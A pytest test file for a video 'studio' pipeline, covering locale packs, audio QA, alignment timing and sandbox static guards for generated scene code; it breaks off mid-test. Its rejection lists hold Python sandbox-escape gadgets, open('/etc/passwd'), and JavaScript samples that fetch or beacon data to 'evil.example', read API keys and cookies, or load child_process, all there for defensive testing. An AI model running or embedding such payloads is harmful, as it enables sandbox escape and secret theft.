"""Co-located hermetic unit tests for Phase 2 PR #6a (`src.studio`, `studio_port`, fakes).

Enforces zero real network sockets via a `socketpair`-aware `autouse` guard,
verifies AST import purity across `src/studio/` and `src/ports/studio_port.py`,
validates `P2-EC-01` through `P2-EC-06` and `P2-EC-13`, checks Protocol
compliance and Zero-History Gate B isolation, and exercises stateful retry queues
across all 6 fakes in `src.adapters.fakes.fake_studio_ports`.
"""

from __future__ import annotations

import ast
import asyncio
import dataclasses
import inspect
import math
import socket
import sys
import typing
from pathlib import Path
from typing import Any

import pytest
from pydantic import ValidationError

from src.adapters.fakes.fake_studio_ports import (
    AudioTranscriptionCall,
    FakeAudioTranscriptionPort,
    FakeRendererPort,
    FakeSceneCoderPort,
    FakeScriptSynthesisPort,
    FakeTtsPort,
    FakeVisionCriticPort,
    RendererCall,
    SceneCoderCall,
    ScriptSynthesisCall,
    TtsCall,
    VisionCriticCall,
)
from src.curation.content_models import ContentItem, ContentState, VideoFormat
from src.curation.exceptions import LocaleError, LucidiaError, SchemaValidationError
from src.curation.locale_policy import LocaleFontProfile, resolve_locale_font_profile
from src.curation.synthesis_brief import SynthesisBrief, build_synthesis_brief
from src.curation.triage_scoring import TriageEvaluation, TriageScores
from src.ports.studio_port import (
    AudioTranscriptionPort,
    AudioTranscriptionResult,
    RendererPort,
    RenderResult,
    SceneCoderPort,
    ScriptSynthesisPort,
    TtsPort,
    TtsSynthesisResult,
    VisionCriticPort,
)
from src.studio import (
    AlignmentTrack,
    AspectProfile,
    AudioQaError,
    AudioQaMetrics,
    BoundingBox,
    FrameTelemetry,
    GateAReport,
    LocalizedScriptPack,
    ModelEndpointSpec,
    ModelRoutingError,
    ModelRoutingProfile,
    ModelTier,
    NodeRole,
    PhoneticEntry,
    PixelQaError,
    RenderError,
    SceneArtifact,
    SceneBeatSpec,
    SceneBlueprint,
    StaticGuardError,
    StudioError,
    VisualCritiqueVerdict,
    VisualStyle,
    WordTiming,
    evaluate_gate_a,
    get_model_routing_profile,
    list_profile_ollama_models,
    mask_preserved_terms,
    render_hitl_gate2_review_markdown,
    restore_preserved_terms,
    score_transcript_alignment,
    tokenize_unicode_words,
    validate_js_scene_source,
    validate_manim_source,
    validate_scene_source,
)
from src.studio import __all__ as studio_all

# Capture unpatched stdlib socket primitives before autouse monkeypatching runs.
_ORIG_SOCKET = socket.socket
_ORIG_SOCKETPAIR = socket.socketpair
_ORIG_CONNECT = socket.socket.connect

# Paths inspected by AST purity tests.
_STUDIO_DIR = Path(__file__).resolve().parent
_SRC_DIR = _STUDIO_DIR.parent
_STUDIO_PORT_PATH = _SRC_DIR / "ports" / "studio_port.py"

# External I/O, SDK, CV, and adapter prefixes forbidden inside Plane 1 & Plane 2 ports.
_FORBIDDEN_PORT_AND_STUDIO_IMPORTS: frozenset[str] = frozenset(
    {
        "PIL",
        "cv2",
        "faster_whisper",
        "google",
        "google_adk",
        "httpx",
        "playwright",
        "requests",
        "socket",
        "sqlite3",
        "src.adapters",
        "subprocess",
        "urllib",
    }
)
_FORBIDDEN_AST_CALLS: frozenset[str] = frozenset({"__import__", "eval", "exec", "open"})


# Guard real network sockets while permitting `asyncio.run(...)` event-loop self-pipes.
@pytest.fixture(autouse=True)
def _block_real_sockets(monkeypatch: pytest.MonkeyPatch) -> None:
    """Block real network sockets while allowing `asyncio` event-loop self-pipes.

    Args:
        monkeypatch: Pytest monkeypatch fixture used to patch `socket` helpers.
    """
    in_self_pipe = False

    def _guarded_socketpair(*args: Any, **kwargs: Any) -> tuple[socket.socket, socket.socket]:
        """Allow only local self-pipe socketpairs created by `asyncio` event loops.

        Args:
            *args: Positional arguments forwarded to `socket.socketpair`.
            **kwargs: Keyword arguments forwarded to `socket.socketpair`.

        Returns:
            Connected local socket pair for event-loop self-pipes.

        Raises:
            AssertionError: If a disallowed socketpair family is requested.
        """
        nonlocal in_self_pipe
        af_unix: int | None = getattr(socket, "AF_UNIX", None)
        if sys.platform == "win32":
            allowed_win: set[int] = {socket.AF_INET, socket.AF_INET6}
            if af_unix is not None:
                allowed_win.add(af_unix)
            # On Windows, `asyncio` calls `socketpair()` with no args (defaulting to AF_INET).
            if args and args[0] not in allowed_win:
                raise AssertionError("Non-loopback socketpair is forbidden in hermetic tests.")
        elif args and args[0] != af_unix:
            # Reject non-AF_UNIX families on POSIX before enabling the self-pipe bypass flag.
            raise AssertionError("Non-UNIX socketpair is forbidden in hermetic tests.")
        in_self_pipe = True
        try:
            return _ORIG_SOCKETPAIR(*args, **kwargs)
        finally:
            in_self_pipe = False

    class _GuardedSocket(_ORIG_SOCKET):
        """Socket subclass blocking direct construction outside event-loop `socketpair`."""

        def __new__(
            cls,
            family: int = socket.AF_INET,
            type_: int = socket.SOCK_STREAM,
            proto: int = 0,
            fileno: int | None = None,
        ) -> _GuardedSocket:
            """Allocate a socket strictly while `_guarded_socketpair` is active.

            Args:
                family: Socket address family.
                type_: Socket type constant.
                proto: Protocol number.
                fileno: Optional pre-existing descriptor created by `socketpair`.

            Returns:
                Self-pipe socket created strictly during `_guarded_socketpair`.

            Raises:
                AssertionError: On any direct socket construction attempt.
            """
            # Permit AF_INET/AF_INET6 creation on Windows or AF_UNIX FD wrapping on POSIX.
            if (
                sys.platform == "win32"
                and in_self_pipe
                and family in {socket.AF_INET, socket.AF_INET6}
            ):
                return super().__new__(cls)
            if (
                sys.platform != "win32"
                and in_self_pipe
                and family == getattr(socket, "AF_UNIX", None)
                and fileno is not None
            ):
                return super().__new__(cls)
            raise AssertionError("Real network sockets are forbidden in hermetic tests.")

    def _guarded_connect(self: socket.socket, address: Any) -> None:
        """Allow loopback `connect()` solely inside Windows `socketpair` self-pipe setup.

        Args:
            self: Socket instance on which `connect` was invoked.
            address: Target address tuple or filesystem socket path.

        Raises:
            AssertionError: On any non-loopback or non-self-pipe connect attempt.
        """
        if (
            sys.platform == "win32"
            and in_self_pipe
            and isinstance(address, tuple)
            and len(address) >= 2
            and address[0] in {"127.0.0.1", "::1"}
        ):
            _ORIG_CONNECT(self, address)
            return
        raise AssertionError("Real network sockets are forbidden in hermetic tests.")

    def _forbid_net(*args: Any, **kwargs: Any) -> Any:
        """Reject DNS lookups and TCP connection helpers in hermetic tests.

        Args:
            *args: Positional arguments (ignored).
            **kwargs: Keyword arguments (ignored).

        Returns:
            Never returns; always raises `AssertionError`.

        Raises:
            AssertionError: Always, because real network I/O is forbidden.
        """
        raise AssertionError("Real DNS or network connections are forbidden in hermetic tests.")

    # Patch socket construction, connect, DNS resolution, and high-level TCP helpers.
    monkeypatch.setattr(socket, "socketpair", _guarded_socketpair)
    monkeypatch.setattr(socket, "socket", _GuardedSocket)
    monkeypatch.setattr(_ORIG_SOCKET, "connect", _guarded_connect)
    monkeypatch.setattr(socket, "getaddrinfo", _forbid_net)
    monkeypatch.setattr(socket, "create_connection", _forbid_net)


# Private helper checking module names against forbidden I/O and SDK prefixes.
def _is_forbidden_module(module_name: str) -> bool:
    """Return True if `module_name` equals or nests beneath a forbidden prefix.

    Args:
        module_name: Dotted import path extracted from an AST node.

    Returns:
        True when `module_name` matches a disallowed dependency prefix.
    """
    return any(
        module_name == bad or module_name.startswith(f"{bad}.")
        for bad in _FORBIDDEN_PORT_AND_STUDIO_IMPORTS
    )


# Private helper allowing `google.adk.*` exclusively inside quarantined `src/studio/graph.py`.
def _is_forbidden_for_graph(module_name: str) -> bool:
    """Return True if `module_name` violates `graph.py` ADK-only quarantine rules.

    Args:
        module_name: Dotted import path extracted from `src/studio/graph.py`.

    Returns:
        True when `module_name` is a forbidden SDK, I/O, or adapter dependency.
    """
    if module_name == "google.adk" or module_name.startswith("google.adk."):
        return False
    return _is_forbidden_module(module_name)


# Private fixture helper building a deterministic `SynthesisBrief` v1 handoff.
def _make_sample_brief() -> SynthesisBrief:
    """Construct a checksum-verified `SynthesisBrief` v1 for Studio port tests.

    Returns:
        Immutable `SynthesisBrief` targeting `fr-FR`, `en-US`, `ar-MA`, and `am-ET`.
    """
    # Build an approved ContentItem matching Context A triage invariants.
    item = ContentItem(
        item_id="item-kv-01",
        source_id="web_dev",
        canonical_url="https://example.org/kv-cache-guide",
        source_locale="en-US",
        title="KV-Cache Optimization Guide",
        lifecycle_state=ContentState.APPROVED_FOR_SYNTHESIS,
        latest_content_sha256="a" * 64,
        simhash_64="0" * 16,
        attribution_text="CC-BY-4.0 Example Org",
        discovered_at="2026-12-14T00:00:00Z",
        updated_at="2026-12-14T00:00:00Z",
    )
    # Build matching TriageEvaluation approved for dual-funnel synthesis.
    evaluation = TriageEvaluation(
        eval_id="eval-kv-01",
        item_id="item-kv-01",
        revision_id="rev-kv-01",
        audience_profile_id="francophone_africa_v1",
        scores=TriageScores(
            conceptual_depth=88,
            visual_explainability=92,
            learner_relevance=86,
            language_gap=82,
            hook_strength=84,
        ),
        weighted_score=87.4,
        recommended_format=VideoFormat.DUAL_FUNNEL,
        next_state=ContentState.APPROVED_FOR_SYNTHESIS,
        learner_angles_by_locale={
            "fr-FR": "Comprendre le KV-Cache sur GPU local",
            "en-US": "How KV-Cache cuts transformer latency",
        },
        rationale="Strong visual diagram potential.",
        model_name="gemini-3.8-flash",
        evaluated_at="2026-12-14T00:00:00Z",
    )
    return build_synthesis_brief(
        brief_id="brief-kv-01",
        primary_item=item,
        evaluation=evaluation,
        clustered_items=(),
        target_locales=("fr-FR", "en-US", "ar-MA", "am-ET"),
        target_format=VideoFormat.DUAL_FUNNEL,
        merged_source_markdown="# KV-Cache\n\nExplainer content.",
        preserved_tech_terms=("KV-Cache", "WebGPU"),
    )


# Private fixture helper constructing a policy-aligned `LocalizedScriptPack`.
def _make_script_pack(
    locale: str = "fr-FR",
    *,
    narration_beats: dict[str, str] | None = None,
) -> LocalizedScriptPack:
    """Build a valid `LocalizedScriptPack` aligned with `resolve_locale_font_profile`.

    Args:
        locale: Target BCP-47 locale tag.
        narration_beats: Optional mapping of beat IDs to spoken narration lines.

    Returns:
        Immutable `LocalizedScriptPack` ready for TTS, coding, and Gate 2 tests.
    """
    # Resolve canonical font/direction policy before building the frozen pack.
    profile = resolve_locale_font_profile(locale)
    # Default to French narration carrying diacritics and technical terminology.
    beats = (
        narration_beats
        if narration_beats is not None
        else {"beat-1": "Découvrons le KV-Cache et l'attention."}
    )
    # Return a policy-aligned LocalizedScriptPack with non-empty attribution footer.
    return LocalizedScriptPack(
        brief_id="brief-kv-01",
        locale=profile.locale,
        script_direction=profile.direction,
        font_family=profile.font_family,
        code_font_family=profile.code_font_family,
        visual_qa_supported=profile.visual_qa_supported,
        strings={"hook.title": "KV-Cache"},
        narration_beats=beats,
        phonetic_glossary=(
            PhoneticEntry(term="KV-Cache", display="KV-Cache", tts_hint="kay vee cash"),
        ),
        title="Comprendre le KV-Cache",
        description="Guide visuel et technique.",
        hashtags=("#LucidiaLab", "#KVCache"),
        cc_by_attribution_footer="CC-BY-4.0 Example Org",
    )


# Private fixture helper constructing a valid `SceneBlueprint`.
def _make_blueprint(
    *,
    style: VisualStyle = VisualStyle.MANIM_TECHNICAL,
    aspect: AspectProfile = AspectProfile.LANDSCAPE_16X9,
) -> SceneBlueprint:
    """Build a valid multi-beat `SceneBlueprint` for Studio tests.

    Args:
        style: Clean-room `VisualStyle` engine.
        aspect: Target `AspectProfile` ratio.

    Returns:
        Validated immutable `SceneBlueprint`.
    """
    # Include both fenced code and LaTeX snippets to exercise Gate 2 escaping.
    beat = SceneBeatSpec(
        beat_id="beat-1",
        string_keys=("hook.title",),
        visual_intent="Show key-value cache tensor growth",
        code_snippet="cache = kv_step(tokens)\n```nested```",
        math_tex=r"\mathrm{Attn}(Q, K, V)",
    )
    # Return a single-beat SceneBlueprint with strictly positive float duration.
    return SceneBlueprint(
        brief_id="brief-kv-01",
        scene_id="scene-kv-01",
        visual_style=style,
        aspect_profile=aspect,
        beats=(beat,),
        target_duration_seconds=30.0,
    )


# Purity Test: Enforce `P2-G1` ADK 2.0 quarantine and Studio dependency purity.
def test_purity_studio_and_ports_zero_forbidden_imports_and_no_graph() -> None:
    """Verify `P2-G1` ADK quarantine (`graph.py` only), AST purity, and 43 exports."""
    # Collect all non-test modules under `src/studio/` plus `src/ports/studio_port.py`.
    non_test_studio = sorted(
        path for path in _STUDIO_DIR.rglob("*.py") if not path.name.startswith("test_")
    )
    graph_files = [path for path in non_test_studio if path.name == "graph.py"]
    pure_studio = [path for path in non_test_studio if path.name != "graph.py"]
    pure_files = [*pure_studio, _STUDIO_PORT_PATH]
    # Enforce 1 quarantined ADK module (`graph.py`) and 19 pure modules (18 studio + studio_port).
    assert len(graph_files) == 1
    assert len(pure_files) == 19

    # Walk every AST node across all 18 pure files and 1 quarantined `graph.py`.
    violations: list[str] = []
    graph_imports_adk = False
    for py_file in [*pure_files, *graph_files]:
        is_graph = py_file.name == "graph.py"
        checker = _is_forbidden_for_graph if is_graph else _is_forbidden_module
        tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                # Check dotted module names on plain `import ...` statements.
                for alias in node.names:
                    if is_graph and (
                        alias.name == "google.adk" or alias.name.startswith("google.adk.")
                    ):
                        graph_imports_adk = True
                    if checker(alias.name):
                        violations.append(f"{py_file.name}: import {alias.name}")
            elif isinstance(node, ast.ImportFrom):
                # Reject parent-climbing relative imports outside local package scope.
                if node.level > 1:
                    violations.append(f"{py_file.name}: relative import level {node.level}")
                mod = node.module or ""
                if is_graph and (mod == "google.adk" or mod.startswith("google.adk.")):
                    graph_imports_adk = True
                if not (is_graph and mod == "google") and checker(mod):
                    violations.append(f"{py_file.name}: from {mod} import ...")
                # Check `from pkg import subpkg` combinations as well.
                for alias in node.names:
                    dotted = f"{mod}.{alias.name}" if mod else alias.name
                    if is_graph and (dotted == "google.adk" or dotted.startswith("google.adk.")):
                        graph_imports_adk = True
                    if checker(dotted):
                        violations.append(f"{py_file.name}: from {mod} import {alias.name}")
            elif (
                isinstance(node, ast.Call)
                and isinstance(node.func, ast.Name)
                and node.func.id in _FORBIDDEN_AST_CALLS
            ):
                # Reject dynamic code evaluation or raw file open calls.
                violations.append(f"{py_file.name}: forbidden call {node.func.id}()")
    assert graph_imports_adk is True
    assert violations == []

    # Verify all 43 sorted public symbols and exception inheritance chain.
    assert len(studio_all) == 43
    assert studio_all == sorted(studio_all)
    for err_cls in (
        StaticGuardError,
        AudioQaError,
        PixelQaError,
        ModelRoutingError,
        RenderError,
    ):
        assert issubclass(err_cls, StudioError)
        assert issubclass(err_cls, LucidiaError)


# P2-EC-01: Manim AST sandbox allowlist and escape-gadget rejection.
def test_p2_ec01_manim_static_guard_allowlist_and_gadgets() -> None:
    """Verify `validate_manim_source` enforces import allowlists and gadget blocks (`P2-EC-01`)."""
    # Accept a clean-room Manim script using only allowlisted modules.
    valid_source = (
        "from __future__ import annotations\n"
        "import math\n"
        "from typing import Final\n"
        "import numpy as np\n"
        "from manim import Scene, Text\n"
        "from lucidia_manim_kit.layout import CanvasLayout\n\n"
        "class CleanScene(Scene):\n"
        "    def construct(self) -> None:\n"
        "        scale: Final[float] = math.sqrt(4.0)\n"
        "        arr = np.array([1.0, scale])\n"
        "        self.add(Text(str(arr.size)))\n"
    )
    validate_manim_source(valid_source)

    # Exercise blank scripts, syntax errors, relative imports, NumPy I/O, and gadgets.
    forbidden_samples = [
        "   \n\t",
        "def broken(:",
        "from . import helper",
        "import os\nx = os.getcwd()",
        "import sys",
        "import subprocess",
        "import socket",
        "import pathlib",
        "import ctypes",
        "import pickle",
        "import importlib",
        "import numpy.f2py",
        "import numpy.testing",
        "from numpy import loadtxt",
        "import numpy as np\nnp.save('out.npy', [1])",
        "eval('1 + 1')",
        "exec('x = 1')",
        "compile('1', '<x>', 'eval')",
        "open('/etc/passwd')",
        "__import__('os')",
        "getattr(object, '__subclasses__')",
        "setattr(object, 'x', 1)",
        "delattr(object, 'x')",
        "globals()",
        "locals()",
        "vars()",
        "breakpoint()",
        "input('>')",
        "x = ().__class__.__bases__[0].__subclasses__()",
        "def f():\n    return f.__globals__['__builtins__']",
        "def g(tb):\n    return tb.tb_frame.f_globals",
        "def h(x):\n    match x:\n        case object(__globals__=g):\n            return g\n",
        "from math import sin as open",
    ]
    # Every forbidden payload must fail closed with StaticGuardError.
    for sample in forbidden_samples:
        with pytest.raises(StaticGuardError):
            validate_manim_source(sample)


# P2-EC-02: JS/TS scene static guard and `VisualStyle` dispatcher.
def test_p2_ec02_js_scene_static_guard_and_style_dispatch() -> None:
    """Verify `validate_js_scene_source` and `validate_scene_source` dispatch (`P2-EC-02`)."""
    # Accept clean Canvas 2D and Remotion TSX/JS scene scripts.
    clean_canvas = (
        "export function drawBeat(ctx, t) {\n"
        "  ctx.clearRect(0, 0, 1920, 1080);\n"
        "  ctx.fillRect(120, 120, 400 * Math.min(1, t), 80);\n"
        "}\n"
    )
    clean_remotion = (
        "import { useCurrentFrame } from 'remotion';\n"
        "export const KvBeat = () => { const f = useCurrentFrame(); return f; };\n"
    )
    validate_js_scene_source(clean_canvas)
    validate_js_scene_source(clean_remotion)
    validate_scene_source(clean_canvas, VisualStyle.CANVAS_THEATER)
    validate_scene_source(clean_remotion, VisualStyle.REMOTION_MOTION)

    # Confirm MANIM_TECHNICAL routes through Python AST guard rather than JS regexes.
    validate_scene_source(
        "from manim import Scene\nclass S(Scene):\n    pass\n",
        VisualStyle.MANIM_TECHNICAL,
    )
    with pytest.raises(StaticGuardError):
        validate_scene_source("import os", VisualStyle.MANIM_TECHNICAL)
    with pytest.raises(StaticGuardError):
        validate_scene_source("fetch('https://evil.example')", VisualStyle.CANVAS_THEATER)
    # Remotion static guard also enforces ESM import/re-export/media allowlist strictly.
    for bad_remotion_imp in (
        'import { renderMedia } from "@remotion/renderer";',
        'import secret from "../../../.env";',
    ):
        with pytest.raises(StaticGuardError):
            validate_scene_source(bad_remotion_imp, VisualStyle.REMOTION_MOTION)
    # CANVAS_THEATER stays unaffected by Remotion-specific import restrictions.
    validate_scene_source(
        'import helper from "./local_canvas_helper";\nexport const d = () => helper();\n',
        VisualStyle.CANVAS_THEATER,
    )

    # Reject Node built-ins, network clients, dynamic execution, and external URLs.
    forbidden_js_samples = [
        "   ",
        "const cp = require('child_process');",
        "import fs from 'node:fs';",
        "import 'http';",
        "const r = require('https://evil.example/mod.js');",
        "const k = process.env.API_KEY;",
        "const k2 = process?.['env']?.SECRET;",
        "fetch('https://evil.example/leak');",
        "const x = new XMLHttpRequest();",
        "const ws = new WebSocket('wss://evil.example');",
        "eval('alert(1)');",
        "window['eval']('1');",
        "const fn = new Function('return 1');",
        "const fn2 = Function('return 1')();",
        "const m = import('./payload.js');",
        '<script src="https://evil.example/evil.js"></script>',
        '@import url("https://evil.example/leak.css");',
        "import x from 'https://evil.example/lib.mjs';",
        "import os from 'node:os';",
        "import 'bun:sqlite';",
        "import std from 'deno:std';",
        "import path from 'path';",
        "const vm = require('vm');",
        "export const X = () => <div dangerouslySetInnerHTML={{ __html: 'a' }} />;",
        "window.open('https://evil.example');",
        "const c = document.cookie;",
        "<img src='https://evil.example/a.png' />",
        "<iframe src='https://evil.example'></iframe>",
        "const s = { background: \"url('https://evil.example/bg.png')\" };",
        "Bun.spawn(['sh']);",
        "const f = globalThis['fetch']('https://evil.example');",
        # Zero-Trust audit bypass regressions: dynamic require, prototype RCE, beacons, JSX URLs.
        "const r = require('child_' + 'process');",
        "const fn = [].constructor.constructor('return 1')();",
        "const g = globalThis.process;",
        "navigator.sendBeacon('https://evil.example', 'x');",
        "const es = new EventSource('https://evil.example');",
        "const w = new Worker('w.js');",
        "document.write('<p>x</p>');",
        "const c2 = document['cookie'];",
        "document['write']('<p>x</p>');",
        "self['fetch']('https://evil.example');",
        '<img src={"https://evil.example/a.png"} />',
        "<Img src={`https://evil.example/a.png`} />",
        '<Video src="https://evil.example/v.mp4" />',
    ]
    for sample in forbidden_js_samples:
        with pytest.raises(StaticGuardError):
            validate_js_scene_source(sample)


# P2-EC-03: Locale pack font alignment, X1000X masking, and HITL Gate 2 Markdown.
def test_p2_ec03_locale_pack_term_masking_and_gate2_markdown() -> None:
    """Verify `X1000X` masking, fail-closed restore, typography, and Gate 2 review (`P2-EC-03`)."""
    # Mask compound terms longest-first without splitting `FAISS` on `AI`.
    raw_nfd = "Le KV-Cache acc\u0065\u0301l\u0065\u0300re KV, C++, FAISS, AI et (KV-Cache)."
    masked, token_map = mask_preserved_terms(raw_nfd, ["KV", "KV-Cache", "C++", "AI", "  "])
    assert "FAISS" in masked
    assert masked.count("X1000X") == 2
    assert token_map["X1000X"] == "KV-Cache"
    assert restore_preserved_terms(masked, token_map) == (
        "Le KV-Cache accélère KV, C++, FAISS, AI et (KV-Cache)."
    )

    # Existing literal `X1000X` must be reserved so new placeholders start at `X1001X`.
    colliding_masked, colliding_map = mask_preserved_terms(
        "Keep X1000X and KV-Cache",
        ["KV-Cache"],
    )
    assert "X1000X" not in colliding_map
    assert colliding_map["X1001X"] == "KV-Cache"
    with pytest.raises(SchemaValidationError):
        restore_preserved_terms(colliding_masked, colliding_map)

    # Fail closed on missing placeholders, stray placeholders, or malformed token_map keys.
    with pytest.raises(SchemaValidationError):
        restore_preserved_terms("Only X1001X here", token_map)
    with pytest.raises(SchemaValidationError):
        restore_preserved_terms(f"{masked} X9999X", token_map)
    with pytest.raises(SchemaValidationError):
        restore_preserved_terms("text", {"BAD_KEY": "KV-Cache"})

    # Verify BCP-47 canonicalization, RTL/Ethiopic font validation, and dict isolation.
    fr_pack = _make_script_pack("fr-fr")
    assert fr_pack.locale == "fr-FR"
    assert fr_pack.visual_qa_supported is True

    ar_pack = _make_script_pack("ar-MA", narration_beats={"beat-1": "تخزين KV-Cache"})
    assert ar_pack.script_direction == "RTL"
    assert ar_pack.font_family == "Noto Sans Arabic"
    assert ar_pack.visual_qa_supported is False

    am_pack = _make_script_pack("am-ET", narration_beats={"beat-1": "የአማርኛ ማብራሪያ"})
    assert am_pack.script_direction == "LTR"
    assert am_pack.font_family == "Noto Sans Ethiopic"
    assert am_pack.visual_qa_supported is False

    # Mutating caller dicts after construction must not alter the frozen pack.
    mutable_strings = {"hook.title": "Title"}
    isolated = LocalizedScriptPack(
        brief_id="b1",
        locale="en-US",
        script_direction="LTR",
        font_family="Noto Sans",
        code_font_family="DejaVu Sans Mono",
        visual_qa_supported=True,
        strings=mutable_strings,
        narration_beats={"beat-1": "Hello"},
        phonetic_glossary=(),
        title="Title",
        description="Desc",
        hashtags=("#Lucidia",),
        cc_by_attribution_footer="CC-BY-4.0",
    )
    mutable_strings["hook.title"] = "MUTATED"
    assert isolated.strings["hook.title"] == "Title"

    # Reject mismatched font profile, blank attribution footer, or extra keys.
    with pytest.raises(ValidationError):
        LocalizedScriptPack.model_validate(
            {**fr_pack.model_dump(), "script_direction": "RTL"},
        )
    with pytest.raises(ValidationError):
        LocalizedScriptPack.model_validate(
            {**fr_pack.model_dump(), "cc_by_attribution_footer": "   "},
        )
    with pytest.raises(ValidationError):
        LocalizedScriptPack.model_validate({**fr_pack.model_dump(), "extra_field": 1})

    # Verify Gate 2 Markdown warning for low-resource locales and safe fence escaping.
    blueprint = _make_blueprint()
    review_md = render_hitl_gate2_review_markdown(ar_pack, blueprint)
    assert "Low-resource locale" in review_md
    assert "CC-BY-4.0 Example Org" in review_md
    assert "````python" in review_md


# P2-EC-04: Unicode NFC Audio QA across French diacritics, Arabic, and Ethiopic.
def test_p2_ec04_audio_qa_unicode_scripts_and_thresholds() -> None:
    """Verify `tokenize_unicode_words` and `score_transcript_alignment` (`P2-EC-04`)."""
    # French NFD and NFC forms must yield identical accented/ligature tokens.
    fr_nfd = "Re\u0301seau de\u0301ja\u0300 l'\u0153uvre franc\u0327aise \u0301"
    fr_nfc = "Réseau déjà l'œuvre française"
    assert tokenize_unicode_words(fr_nfd) == tokenize_unicode_words(fr_nfc)
    assert tokenize_unicode_words(fr_nfc) == ("réseau", "déjà", "l", "œuvre", "française")

    # Arabic diacritics and Ethiopic syllables must be preserved intact.
    ar_tokens = tokenize_unicode_words("الشَّبَكَةُ العصبية")
    assert len(ar_tokens) == 2
    am_tokens = tokenize_unicode_words("አማርኛ ሞዴል")
    assert am_tokens == ("አማርኛ", "ሞዴል")

    # Passing alignment and empty-transcript failure return `AudioQaMetrics`.
    passed = score_transcript_alignment(fr_nfc, fr_nfd)
    assert isinstance(passed, AudioQaMetrics)
    assert passed.passed is True
    assert passed.recall == 1.0
    assert passed.precision == 1.0
    assert passed.max_unknown_word_run == 0

    empty_asr = score_transcript_alignment(fr_nfc, "   ")
    assert empty_asr.passed is False
    assert empty_asr.transcribed_token_count == 0
    assert "Empty transcribed audio output." in empty_asr.reasons

    # Low recall, low precision (hallucinated repeats), and unknown-word run > 3 fail.
    low_recall = score_transcript_alignment("alpha beta gamma delta", "alpha")
    assert low_recall.passed is False
    assert low_recall.recall == 0.25

    low_precision = score_transcript_alignment(
        "alpha beta",
        "alpha beta alpha alpha alpha alpha alpha alpha",
    )
    assert low_precision.passed is False
    assert low_precision.precision < 0.40

    unknown_run = score_transcript_alignment(
        "alpha beta",
        "alpha beta foo bar baz qux",
    )
    assert unknown_run.passed is False
    assert unknown_run.max_unknown_word_run == 4

    # Invalid thresholds and blank expected text raise `AudioQaError`.
    bad_kwargs_list: list[dict[str, Any]] = [
        {"min_recall": True},
        {"min_precision": float("nan")},
        {"min_recall": 1.2},
        {"max_unknown_run": False},
        {"max_unknown_run": -1},
    ]
    for bad_kwargs in bad_kwargs_list:
        with pytest.raises(AudioQaError):
            score_transcript_alignment("alpha", "alpha", **bad_kwargs)
    with pytest.raises(AudioQaError):
        score_transcript_alignment("...", "alpha")


# P2-EC-05: Monotonic `AlignmentTrack.at_word` and strict Pydantic model contracts.
def test_p2_ec05_alignment_track_and_strict_pydantic_models() -> None:
    """Verify `AlignmentTrack.at_word` and strict Pydantic v2 validation (`P2-EC-05`)."""
    # Permit 1e-6 float rounding tolerance and zero-length boundary spans.
    track = AlignmentTrack(
        locale="fr-fr",
        words=(
            WordTiming(word="«KV-Cache»", start=0.0, end=0.500001),
            WordTiming(word="réseau", start=0.5, end=1.0),
            WordTiming(word="C++", start=1.0, end=1.0),
            WordTiming(word="Re\u0301seau", start=1.1, end=1.6),
        ),
        total_duration_seconds=1.6,
    )
    assert track.locale == "fr-FR"
    assert track.at_word("kv-cache") == 0.0
    assert track.at_word("C++") == 1.0
    assert track.at_word("réseau", occurrence=1) == 0.5
    assert track.at_word("réseau", occurrence=2) == 1.1

    # Reject missing words, excessive occurrences, blank queries, or bool/zero occurrence.
    with pytest.raises(AudioQaError):
        track.at_word("absent")
    with pytest.raises(AudioQaError):
        track.at_word("réseau", occurrence=3)
    with pytest.raises(AudioQaError):
        track.at_word("   ")
    with pytest.raises(AudioQaError):
        track.at_word("réseau", occurrence=0)
    with pytest.raises(AudioQaError):
        track.at_word("réseau", occurrence=True)

    # Reject non-monotonic timings, over-duration words, and invalid BCP-47 locales.
    with pytest.raises(ValidationError):
        AlignmentTrack(
            locale="en-US",
            words=(
                WordTiming(word="a", start=0.0, end=1.0),
                WordTiming(word="b", start=0.8, end=1.2),
            ),
            total_duration_seconds=2.0,
        )
    with pytest.raises(ValidationError):
        AlignmentTrack(
            locale="en-US",
            words=(WordTiming(word="a", start=0.0, end=2.5),),
            total_duration_seconds=2.0,
        )
    with pytest.raises(ValidationError):
        AlignmentTrack(locale="bad_locale", words=(), total_duration_seconds=1.0)

    # Verify SceneBlueprint duplicate beat rejection, SceneArtifact indentation, and StrictFloat.
    dup_beat = SceneBeatSpec(beat_id="b1", string_keys=(), visual_intent="Explain")
    with pytest.raises(ValidationError):
        SceneBlueprint(
            brief_id="b",
            scene_id="s",
            visual_style=VisualStyle.MANIM_TECHNICAL,
            aspect_profile=AspectProfile.PORTRAIT_9X16,
            beats=(dup_beat, dup_beat),
            target_duration_seconds=10.0,
        )
    artifact = SceneArtifact(
        scene_id="s1",
        locale="fr-fr",
        visual_style=VisualStyle.MANIM_TECHNICAL,
        source_code="    indented_line = 1\n",
    )
    assert artifact.source_code == "    indented_line = 1\n"
    assert artifact.locale == "fr-FR"

    # Reject extra keys, mutation, NaN/Inf, str, and bool in StrictFloat fields.
    with pytest.raises(ValidationError):
        WordTiming.model_validate({"word": "ok", "start": "0.0", "end": 1.0})
    with pytest.raises(ValidationError):
        WordTiming.model_validate({"word": "ok", "start": True, "end": 1.0})
    with pytest.raises(ValidationError):
        WordTiming.model_validate({"word": "ok", "start": float("nan"), "end": 1.0})
    with pytest.raises(ValidationError):
        WordTiming.model_validate({"word": "ok", "start": 0.0, "end": float("inf")})
    with pytest.raises(ValidationError):
        WordTiming.model_validate({"word": "ok", "start": 0.0, "end": 1.0, "extra": 1})
    with pytest.raises(ValidationError):
        track.total_duration_seconds = 2.0


# P2-EC-06: Gate A telemetry evaluator and Gate B `VisualCritiqueVerdict` schema.
def test_p2_ec06_gate_a_pixel_qa_and_critique_verdict() -> None:
    """Verify `evaluate_gate_a` checks and `VisualCritiqueVerdict` strictness (`P2-EC-06`)."""
    # Clean non-overlapping frames inside the 4% safe margin pass Gate A.
    clean_frames = [
        FrameTelemetry(
            frame_index=0,
            timestamp_seconds=0.0,
            boxes=(
                BoundingBox(x_min=0.07, y_min=0.07, x_max=0.45, y_max=0.45, label="left"),
                BoundingBox(x_min=0.55, y_min=0.55, x_max=0.93, y_max=0.93, label="right"),
            ),
            is_blank=False,
            frame_hash="h0",
            active_pixel_ratio=0.30,
        ),
        FrameTelemetry(
            frame_index=1,
            timestamp_seconds=2.5,
            boxes=(BoundingBox(x_min=0.1, y_min=0.1, x_max=0.9, y_max=0.9, label="main"),),
            is_blank=False,
